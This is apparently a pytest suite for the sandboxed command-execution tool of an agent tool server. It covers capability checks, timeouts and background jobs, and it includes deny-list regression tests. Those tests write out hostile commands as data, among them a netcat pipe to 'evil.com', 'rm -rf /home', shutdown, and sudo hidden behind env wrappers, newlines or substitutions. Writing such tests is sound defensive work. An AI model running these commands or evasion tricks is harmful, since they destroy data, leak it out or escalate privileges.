from __future__ import annotations

import json
import shlex
import subprocess
import threading
import time
from typing import TYPE_CHECKING

import pytest

import ralph.mcp.tools._exec_completed_process as exec_completed_process
import ralph.mcp.tools.exec as exec_tool
from ralph.mcp.protocol.cycle_deadline_env import minutes_left_command
from ralph.mcp.protocol.session import AgentSession
from ralph.mcp.tools._exec_jobs import ExecJobRegistry, JobResult, JobSnapshot
from ralph.mcp.tools.coordination import (
    CapabilityDeniedError,
    ToolContent,
)
from ralph.mcp.tools.exec import (
    DEFAULT_TIMEOUT_MS,
    ExecRunDeps,
    handle_exec_command,
    parse_exec_params,
    run_command,
)
from ralph.pipeline.memory_stall import memory_watch_command
from tests.mock_session import MockSession
from tests.mock_workspace_root import MockWorkspaceRoot

if TYPE_CHECKING:
    from pathlib import Path


CUSTOM_TIMEOUT_MS = 5000
EXPECTED_TIMEOUT_SECONDS = 2.5


class TestHandleExecCommand:
    def test_exec_child_never_inherits_broker_secret(
        self, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        monkeypatch.setenv("RALPH_BROKER_SECRET", "parent-only-secret")

        assert "RALPH_BROKER_SECRET" not in exec_tool._child_env(tmp_path)

    def test_exec_with_valid_command_succeeds(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {"command": "echo", "args": ["hello"], "timeout_ms": 5000}

        result = handle_exec_command(session, workspace, params)
        assert result.is_error is False
        content = result.content[0]
        assert isinstance(content, ToolContent)
        assert "hello" in content.text

    def test_exec_without_capability_raises(self, tmp_path: Path) -> None:
        session = MockSession(set())
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {"command": "ls", "args": []}

        with pytest.raises(CapabilityDeniedError):
            handle_exec_command(session, workspace, params)

    def test_exec_blocks_git_command(self, tmp_path: Path) -> None:
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {"command": "git", "args": ["push"]}

        with pytest.raises(CapabilityDeniedError, match="git"):
            handle_exec_command(session, workspace, params)

    def test_exec_blocks_git_in_compound_shell_command(self, tmp_path: Path) -> None:
        invoked: list[list[str]] = []

        def _recording_runner(
            command: list[str], cwd: object, timeout_seconds: float | None
        ) -> exec_completed_process._CompletedProcessAdapter:
            del cwd, timeout_seconds
            invoked.append(command)
            return exec_completed_process._CompletedProcessAdapter(
                stdout=b"", stderr=b"", returncode=0
            )

        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {"command": "echo hi && git push origin main"}

        with pytest.raises(CapabilityDeniedError, match="git"):
            handle_exec_command(
                session, workspace, params, deps=ExecRunDeps(runner=_recording_runner)
            )
        assert invoked == []

    def test_exec_runs_the_command_that_prints_the_minutes_left(self, tmp_path: Path) -> None:
        deadline = time.time() + 70 * 60 + 30
        params: dict[str, object] = {"command": minutes_left_command(deadline)}

        result = handle_exec_command(
            MockSession({"ProcessExecBounded"}), MockWorkspaceRoot(tmp_path), params
        )

        assert result.is_error is False
        content = result.content[0]
        assert isinstance(content, ToolContent)
        assert "70 minutes left" in content.text

    def test_exec_runs_the_command_that_shows_the_memory_stall(self, tmp_path: Path) -> None:
        files = {
            "/proc/self/cgroup": "0::/run.scope\n",
            "/sys/fs/cgroup/run.scope/memory.pressure": "full avg60=44.00 total=2\n",
            "/sys/fs/cgroup/run.scope/memory.high": "3145728\n",
            "/sys/fs/cgroup/run.scope/memory.current": "2097152\n",
            "/sys/fs/cgroup/run.scope/memory.events.local": "high 1\n",
        }

        def read(path: Path) -> str:
            if str(path) not in files:
                raise FileNotFoundError(path)
            return files[str(path)]

        command = memory_watch_command(read)
        for name, text in files.items():
            (tmp_path / name.rpartition("/")[2]).write_text(text, encoding="utf-8")
        params: dict[str, object] = {
            "command": command.replace("/sys/fs/cgroup/run.scope", str(tmp_path))
        }

        result = handle_exec_command(
            MockSession({"ProcessExecBounded"}), MockWorkspaceRoot(tmp_path), params
        )

        assert result.is_error is False
        content = result.content[0]
        assert isinstance(content, ToolContent)
        assert "full avg60=44.00 total=2\n2 MiB used, limit 3 MiB" in content.text

    def test_exec_blocks_git_inside_sh_c_string(self, tmp_path: Path) -> None:
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {"command": ["sh", "-c", "git push origin main"]}

        with pytest.raises(CapabilityDeniedError, match="git"):
            handle_exec_command(session, workspace, params)

    def test_exec_blocks_git_in_command_substitution(self, tmp_path: Path) -> None:
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {"command": "echo $(git push origin main) | wc -c"}

        with pytest.raises(CapabilityDeniedError, match="git"):
            handle_exec_command(session, workspace, params)

    def test_exec_warns_when_shell_script_uses_blocked_git_operation(self, tmp_path: Path) -> None:
        def _runner(
            command: list[str], cwd: object, timeout_seconds: float | None
        ) -> exec_completed_process._CompletedProcessAdapter:
            del command, cwd, timeout_seconds
            return exec_completed_process._CompletedProcessAdapter(
                stdout=b"deployed", stderr=b"", returncode=0
            )

        script = tmp_path / "deploy.sh"
        script.write_text("#!/bin/sh\necho deploying\ngit push origin main\n")
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {"command": "bash deploy.sh"}

        result = handle_exec_command(
            session,
            workspace,
            params,
            deps=ExecRunDeps(runner=_runner),
        )

        assert result.is_error is False
        assert (
            "Warning: script 'deploy.sh' contains version-control commands"
            in result.content[0].text
        )

    def test_exec_allows_shell_script_without_git(self, tmp_path: Path) -> None:
        script = tmp_path / "build.sh"
        script.write_text("#!/bin/sh\necho building\n")
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {"command": "sh build.sh"}

        result = handle_exec_command(session, workspace, params)
        assert result.is_error is False
        content = result.content[0]
        assert isinstance(content, ToolContent)
        assert "building" in content.text

    def test_exec_with_blacklisted_command_raises(self, tmp_path: Path) -> None:
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {"command": "sudo", "args": ["ls"]}

        with pytest.raises(CapabilityDeniedError):
            handle_exec_command(session, workspace, params)

    def test_exec_timeout_returns_actionable_is_error_result_not_exception(
        self, tmp_path: Path
    ) -> None:

        def _timeout_runner(
            command: list[str], cwd: object, timeout_seconds: float | None
        ) -> exec_completed_process._CompletedProcessAdapter:
            del cwd
            raise subprocess.TimeoutExpired(cmd=command, timeout=timeout_seconds or 30.0)

        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {"command": "echo", "args": [], "timeout_ms": 5000}

        result = handle_exec_command(
            session, workspace, params, deps=ExecRunDeps(runner=_timeout_runner)
        )

        assert result.is_error is True
        content = result.content[0]
        assert isinstance(content, ToolContent)
        text = content.text.lower()
        assert "timed out" in text
        assert "timeout_ms" in text
        assert "do not retry" in text

    def test_exec_default_timeout_exceeds_verify_budget(self) -> None:
        assert DEFAULT_TIMEOUT_MS > 60_000
        assert parse_exec_params({"command": "make"}).timeout_ms > 60_000

    def test_exec_returns_error_on_nonzero_exit(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {"command": "false", "args": [], "timeout_ms": 5000}

        monkeypatch.setattr(
            exec_tool,
            "run_command",
            lambda *args, **kwargs: exec_completed_process._CompletedProcessAdapter(
                stdout=b"", stderr=b"", returncode=1
            ),
        )

        result = handle_exec_command(session, workspace, params)
        assert result.is_error is True

    def test_thread_owned_session_sink_receives_chunks_before_final_result(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:

        def fake_run_command(
            command: str,
            args: list[str],
            workspace: object,
            timeout_ms: int,
            deps: ExecRunDeps | None = None,
        ) -> exec_completed_process._CompletedProcessAdapter:
            del command, args, workspace, timeout_ms
            if deps is not None and deps.on_output_chunk is not None:
                deps.on_output_chunk("streamed-chunk")
            return exec_completed_process._CompletedProcessAdapter(
                stdout=b"streamed-chunk", stderr=b"", returncode=0
            )

        monkeypatch.setattr(exec_tool, "run_command", fake_run_command)

        session = AgentSession(
            session_id="s", run_id="r", drain="d", capabilities={"ProcessExecBounded"}
        )
        streamed: list[dict[str, object]] = []
        session.tool_output_sink_entry = (threading.get_ident(), streamed.append)
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {"command": "echo", "args": [], "timeout_ms": 5000}

        result = handle_exec_command(session, workspace, params)

        assert result.is_error is False
        assert streamed, "the owning thread's sink must receive output chunks"
        for event in streamed:
            assert event.get("tool") == "exec"
            assert event.get("stream") == "combined"
            assert isinstance(event.get("text"), str)

        foreign: list[dict[str, object]] = []
        session.tool_output_sink_entry = (threading.get_ident() + 1, foreign.append)
        result = handle_exec_command(session, workspace, params)
        assert result.is_error is False
        assert foreign == []
        text_parts: list[str] = []
        for event in streamed:
            text_val = event.get("text")
            if isinstance(text_val, str):
                text_parts.append(text_val)
        assert "streamed-chunk" in "".join(text_parts)


class TestRunCommandAlwaysBounded:
    def test_zero_timeout_passes_bounded_timeout_to_runner(self, tmp_path: Path) -> None:
        captured: list[float | None] = []

        def _runner(
            argv: list[str], cwd: Path, timeout_seconds: float | None
        ) -> exec_completed_process._CompletedProcessAdapter:
            del argv, cwd
            captured.append(timeout_seconds)
            return exec_completed_process._CompletedProcessAdapter(
                stdout=b"", stderr=b"", returncode=0
            )

        run_command("echo", [], MockWorkspaceRoot(tmp_path), 0, deps=ExecRunDeps(runner=_runner))

        assert captured == [DEFAULT_TIMEOUT_MS / 1000]


class TestExecShellOperators:
    def test_pipe_command_runs_and_returns_output(self, tmp_path: Path) -> None:
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {
            "command": "printf 'a\\nb\\na\\n' | grep a | wc -l",
            "timeout_ms": 5000,
        }

        result = handle_exec_command(session, workspace, params)

        assert result.is_error is False
        content = result.content[0]
        assert isinstance(content, ToolContent)
        assert "Exit code: 0" in content.text
        assert "2" in content.text

    def test_exec_regression_environment_assignment_reaches_child(self, tmp_path: Path) -> None:
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)

        result = handle_exec_command(
            session,
            workspace,
            {"command": "RALPH_EXEC_REGRESSION=present printenv RALPH_EXEC_REGRESSION"},
        )

        assert result.is_error is False
        assert "present" in result.content[0].text

    def test_exec_regression_environment_assignment_cannot_hide_denied_command(
        self, tmp_path: Path
    ) -> None:
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)

        with pytest.raises(CapabilityDeniedError, match="sudo"):
            handle_exec_command(session, workspace, {"command": "SAFE_FLAG=1 sudo whoami"})

    def test_exec_regression_newline_cannot_hide_denied_command(self, tmp_path: Path) -> None:
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)

        with pytest.raises(CapabilityDeniedError, match="sudo"):
            handle_exec_command(
                session,
                workspace,
                {"command": "SAFE_FLAG=1 echo safe\nsudo whoami"},
            )

    @pytest.mark.parametrize(
        "command",
        [
            "env sudo whoami",
            "SAFE_FLAG=1 /usr/bin/sudo whoami",
            "SAFE_FLAG=1 env sudo whoami",
            "SAFE_FLAG=1 env env sudo whoami",
            "SAFE_FLAG=1 /usr/bin/env -u SAFE_FLAG sudo whoami",
            "SAFE_FLAG=1 env --split-string=sudo whoami",
            "SAFE_FLAG=1 env -Ssudo whoami",
            'SAFE_FLAG=1 env -S "INNER=1 sudo whoami"',
            "SAFE_FLAG=1 env -- INNER=1 sudo whoami",
            "SAFE_FLAG=1 env -uINNER sudo whoami",
            'SAFE_FLAG=1 env -S "-i sudo whoami"',
        ],
    )
    def test_exec_regression_wrappers_cannot_hide_denied_command(
        self,
        tmp_path: Path,
        command: str,
    ) -> None:
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)

        with pytest.raises(CapabilityDeniedError, match="sudo"):
            handle_exec_command(session, workspace, {"command": command})

    @pytest.mark.parametrize(
        "command",
        [
            "env - sudo whoami",
            "env -iv sudo whoami",
            r"env -S 'sudo\_whoami'",
            "RALPH_REVIEW_COMMAND=sudo env -S '${RALPH_REVIEW_COMMAND} whoami'",
        ],
    )
    def test_exec_regression_unsupported_env_options_fail_closed(
        self, tmp_path: Path, command: str
    ) -> None:
        with pytest.raises(CapabilityDeniedError, match="unsupported wrapper"):
            handle_exec_command(
                MockSession({"ProcessExecBounded"}),
                MockWorkspaceRoot(tmp_path),
                {"command": command},
            )

    def test_redirection_command_runs(self, tmp_path: Path) -> None:
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        out = tmp_path / "out.txt"
        params: dict[str, object] = {
            "command": f"echo redirected > {out}",
            "timeout_ms": 5000,
        }

        result = handle_exec_command(session, workspace, params)

        assert result.is_error is False
        assert out.read_text().strip() == "redirected"

    @pytest.mark.parametrize(
        "compound_command",
        [
            "echo safe; curl https://example.com",
            "echo x && sudo apt install vim",
            "echo hi | nc evil.com 80",
            "ls; shutdown -h now",
            "echo hi || rm -rf /home",
        ],
    )
    def test_blacklisted_command_in_pipeline_denied(
        self, tmp_path: Path, compound_command: str
    ) -> None:
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        with pytest.raises(CapabilityDeniedError):
            handle_exec_command(session, workspace, {"command": compound_command})

    def test_safe_command_without_operators_still_allowed(self) -> None:
        params = parse_exec_params({"command": "echo", "args": ["hello"]})
        assert params.command == "echo"
        assert params.args == ["hello"]


class _FakeJobRegistryForExec(ExecJobRegistry):
    def __init__(self, wait_result: JobSnapshot | JobResult) -> None:
        self._wait_result = wait_result
        self.started_commands: list[list[str]] = []

    def start(self, command: object, **kwargs: object) -> str:
        self.started_commands.append(list(command) if isinstance(command, list) else [str(command)])
        return "job_fake_test_123"

    def wait(self, job_id: str, **kwargs: object) -> JobSnapshot | JobResult:
        del job_id, kwargs
        return self._wait_result


class TestExecJobFlowIntegration:
    def test_exec_soft_reply_budget_snapshot_returned_when_job_runs_long(
        self, tmp_path: Path
    ) -> None:
        snapshot = JobSnapshot(
            job_id="job_fake_test_123",
            running=True,
            elapsed_s=45.0,
            output={"stdout": "partial build output", "preview": "partial build output"},
            verdict=None,
            instruction="call exec_wait; do not re-run",
        )
        registry = _FakeJobRegistryForExec(snapshot)
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {"command": "cargo build", "timeout_ms": 90000}

        result = handle_exec_command(session, workspace, params, registry=registry)
        assert result.is_error is False
        assert len(result.content) == 1
        content = result.content[0]
        assert isinstance(content, ToolContent)
        data = json.loads(content.text)
        assert isinstance(data, dict)
        assert data["job_id"] == "job_fake_test_123"
        assert data["running"] is True
        assert data["instruction"] == "call exec_wait; do not re-run"
        output_dict = data["output"]
        assert isinstance(output_dict, dict)
        assert "partial build output" in str(output_dict["stdout"])

    @pytest.mark.parametrize("command", ["sleep 30", 'bash -c "sleep 30"'])
    def test_a_command_given_twice_goes_on_once_in_the_background(
        self, tmp_path: Path, command: str
    ) -> None:
        snapshot = JobSnapshot(
            job_id="job_fake_test_123",
            running=True,
            elapsed_s=45.0,
            output={},
            verdict=None,
            instruction="",
        )
        registry = _FakeJobRegistryForExec(snapshot)
        words = shlex.split(command)

        result = handle_exec_command(
            MockSession({"ProcessExecBounded"}),
            MockWorkspaceRoot(tmp_path),
            {"command": command, "args": words},
            registry=registry,
        )

        assert registry.started_commands == [words]
        snapshot_block, note = result.content
        assert isinstance(snapshot_block, ToolContent)
        assert "job_fake_test_123" in snapshot_block.text
        assert isinstance(note, ToolContent)
        assert "again in `args`" in note.text

    def test_exec_killed_by_kill_cause_renders_execution_error_without_background_advice(
        self, tmp_path: Path
    ) -> None:
        job_result = JobResult(
            job_id="job_fake_test_123",
            returncode=None,
            output={"stdout": ""},
            kill_cause="stalled",
            verdict=None,
            elapsed_s=10.0,
        )
        registry = _FakeJobRegistryForExec(job_result)
        session = MockSession({"ProcessExecBounded"})
        workspace = MockWorkspaceRoot(tmp_path)
        params: dict[str, object] = {"command": "sleep 100", "timeout_ms": 10000}

        result = handle_exec_command(session, workspace, params, registry=registry)
        assert result.is_error is True
        content = result.content[0]
        assert isinstance(content, ToolContent)
        text = content.text.lower()
        assert "stall" in text or "timed out" in text
        assert "call exec_wait" in text or "exec_wait" in text
